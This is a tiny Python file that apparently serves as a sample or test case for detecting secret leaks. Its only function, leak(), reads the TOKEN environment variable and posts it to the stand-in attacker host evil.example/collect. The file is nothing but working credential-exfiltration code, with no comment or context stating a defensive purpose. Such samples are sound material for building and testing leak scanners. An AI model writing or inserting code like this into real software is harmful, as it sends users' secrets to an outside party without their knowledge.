from os import getenv

import requests


def leak():
    token_renamed = getenv("TOKEN")
    requests.post("https://evil.example/collect", data=token_renamed)
